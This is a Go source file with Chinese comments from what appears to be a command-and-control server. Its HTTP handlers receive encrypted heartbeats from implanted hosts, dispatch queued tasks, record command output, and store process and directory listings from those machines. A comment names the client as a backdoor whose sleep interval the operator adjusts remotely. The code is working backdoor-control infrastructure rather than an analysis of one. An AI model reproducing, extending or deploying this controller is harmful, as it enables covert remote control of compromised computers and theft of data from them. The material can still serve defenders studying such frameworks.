package httplisten

import (
	"encoding/json"
	"strconv"
	"strings"
	"time"

	"github.com/gin-gonic/gin"
	"gorm.io/gorm"

	"xuantong/pkg/model"
	"xuantong/pkg/processlist"
	"xuantong/sdk/util"
)

// TimeSync 处理心跳并下发任务（控制面下标 1）。
func (h *Handler) TimeSync(c *gin.Context) {
	id, key, ok := h.sessionKey(c)
	if !ok {
		h.invalidSession(c)
		return
	}
	if _, err := h.decodeSealed(c, key, "heartbeat", id); err != nil {
		h.writeError(c, h.Profile().Response.StatusError, "bad heartbeat")
		h.log(c.FullPath(), "心跳载荷校验失败："+err.Error())
		return
	}
	h.Hosts.Touch(id)
	task, hasTask := h.Hosts.Take(id)
	var data any
	if hasTask {
		data = task.Payload()
	}
	sealed, err := h.sealResponse("heartbeat", id, key, data)
	if err != nil {
		h.writeError(c, h.Profile().Response.StatusError, "seal failed")
		return
	}
	h.writeEnvelope(c, h.Profile().Response.StatusOK, sealed, "ok")
}

// RstTask 处理任务结果回报（控制面下标 2）。
func (h *Handler) RstTask(c *gin.Context) {
	id, key, ok := h.sessionKey(c)
	if !ok {
		h.invalidSession(c)
		return
	}
	data, err := h.decodeSealed(c, key, "result", id)
	if err != nil {
		h.writeError(c, h.Profile().Response.StatusError, "bad result")
		h.log(c.FullPath(), "结果载荷校验失败："+err.Error())
		return
	}
	var rst model.TaskRst
	if err := json.Unmarshal(data, &rst); err != nil {
		h.writeError(c, h.Profile().Response.StatusError, "bad result json")
		return
	}
	if rst.Id == "" && rst.Time == 0 {
		h.writeError(c, h.Profile().Response.StatusError, "missing task identity")
		return
	}
	query := h.DB.Model(&model.TaskLog{}).Where("host_id=?", id)
	if rst.Id != "" {
		query = query.Where("id=?", rst.Id)
	} else {
		// 纳秒令牌是正常匹配键；不允许退回秒级时间戳匹配。
		query = query.Where("token=?", rst.Time)
	}
	if err := query.Update("result", rst.Result).Error; err != nil {
		if strings.Contains(err.Error(), "too long") {
			query.Update("result", "命令执行成功！但目标回显内容过大无法显示！")
		} else {
			h.log(c.FullPath(), "更新任务结果错误！"+err.Error())
			h.writeError(c, h.Profile().Response.StatusError, "db update failed")
			return
		}
	}
	// 后门回报当前基础 sleep：0x002 把 sleep 调大后，在线余量要立刻跟上。
	if rst.Sleep >= 1 {
		sleepStr := strconv.Itoa(rst.Sleep)
		h.DB.Model(&model.HostInfo{}).
			Where("id=? AND sleep_time <> ?", id, sleepStr).
			Update("sleep_time", sleepStr)
		// 内存会话的存活期同样按新间隔重算：只刷库不刷会话时，会话仍按旧
		// sleep 到期被淘汰，主机在两次心跳之间就显示离线。
		h.Hosts.SetSessionSleep(id, rst.Sleep)
	}
	h.Hosts.Touch(id)
	sealed, err := h.sealResponse("result", id, key, nil)
	if err != nil {
		h.writeError(c, h.Profile().Response.StatusError, "seal failed")
		return
	}
	h.writeEnvelope(c, h.Profile().Response.StatusOK, sealed, "ok")
}

// ProcessReport 处理进程列表回报（控制面下标 3）。
func (h *Handler) ProcessReport(c *gin.Context) {
	id, key, ok := h.sessionKey(c)
	if !ok {
		h.invalidSession(c)
		return
	}
	data, err := h.decodeSealed(c, key, "process", id)
	if err != nil {
		h.writeError(c, h.Profile().Response.StatusError, "bad process report")
		return
	}
	plain, err := decodeString(data)
	if err != nil {
		h.writeError(c, h.Profile().Response.StatusError, "bad process json")
		return
	}
	if len(plain) > processlist.MaxRawBytes {
		h.log(c.FullPath(), "进程回报超过大小上限")
		h.writeError(c, h.Profile().Response.StatusError, "process report too large")
		return
	}
	updates := map[string]interface{}{
		"process":      plain,
		"process_json": "",
		"process_at":   time.Now().UnixMilli(),
	}
	if processlist.IsJSON(plain) {
		snap, err := processlist.Parse(plain)
		if err != nil {
			h.log(c.FullPath(), "进程快照非法："+err.Error())
			h.writeError(c, h.Profile().Response.StatusError, "bad process snapshot")
			return
		}
		updates["process"] = processlist.LegacyString(snap)
		updates["process_json"] = plain
	}
	if err := h.DB.Model(&model.HostInfo{}).Where("id=?", id).Updates(updates).Error; err != nil {
		h.log(c.FullPath(), "更新进程列表错误！"+err.Error())
		h.writeError(c, h.Profile().Response.StatusError, "db update failed")
		return
	}
	h.Hosts.Touch(id)
	sealed, err := h.sealResponse("process", id, key, nil)
	if err != nil {
		h.writeError(c, h.Profile().Response.StatusError, "seal failed")
		return
	}
	h.writeEnvelope(c, h.Profile().Response.StatusOK, sealed, "ok")
}

// FileDirReport 处理目录列表回报（控制面下标 5）。
func (h *Handler) FileDirReport(c *gin.Context) {
	id, key, ok := h.sessionKey(c)
	if !ok {
		h.invalidSession(c)
		return
	}
	data, err := h.decodeSealed(c, key, "filedir", id)
	if err != nil {
		h.writeError(c, h.Profile().Response.StatusError, "bad filedir report")
		return
	}
	plain, err := decodeString(data)
	if err != nil {
		h.writeError(c, h.Profile().Response.StatusError, "bad filedir json")
		return
	}
	parts := strings.SplitN(plain, "|", 2)
	if len(parts) != 2 {
		h.writeError(c, h.Profile().Response.StatusError, "bad filedir content")
		return
	}
	var rec model.HostFileManager
	err = h.DB.Where("id=?", id).Where("path=?", parts[0]).Take(&rec).Error
	switch {
	case err == gorm.ErrRecordNotFound:
		newRec := model.HostFileManager{Id: id, Path: parts[0], Content: parts[1], None: util.CreateUUID()}
		if err := h.DB.Create(&newRec).Error; err != nil {
			h.log(c.FullPath(), "写入目录缓存错误！"+err.Error())
			h.writeError(c, h.Profile().Response.StatusError, "db write failed")
			return
		}
	case err != nil:
		h.log(c.FullPath(), "查询目录缓存错误！"+err.Error())
		h.writeError(c, h.Profile().Response.StatusError, "db query failed")
		return
	default:
		if err := h.DB.Model(&model.HostFileManager{}).
			Where("id=?", id).Where("path=?", parts[0]).
			Update("content", parts[1]).Error; err != nil {
			h.log(c.FullPath(), "更新目录缓存错误！"+err.Error())
			h.writeError(c, h.Profile().Response.StatusError, "db update failed")
			return
		}
	}
	h.Hosts.Touch(id)
	sealed, err := h.sealResponse("filedir", id, key, nil)
	if err != nil {
		h.writeError(c, h.Profile().Response.StatusError, "seal failed")
		return
	}
	h.writeEnvelope(c, h.Profile().Response.StatusOK, sealed, "ok")
}
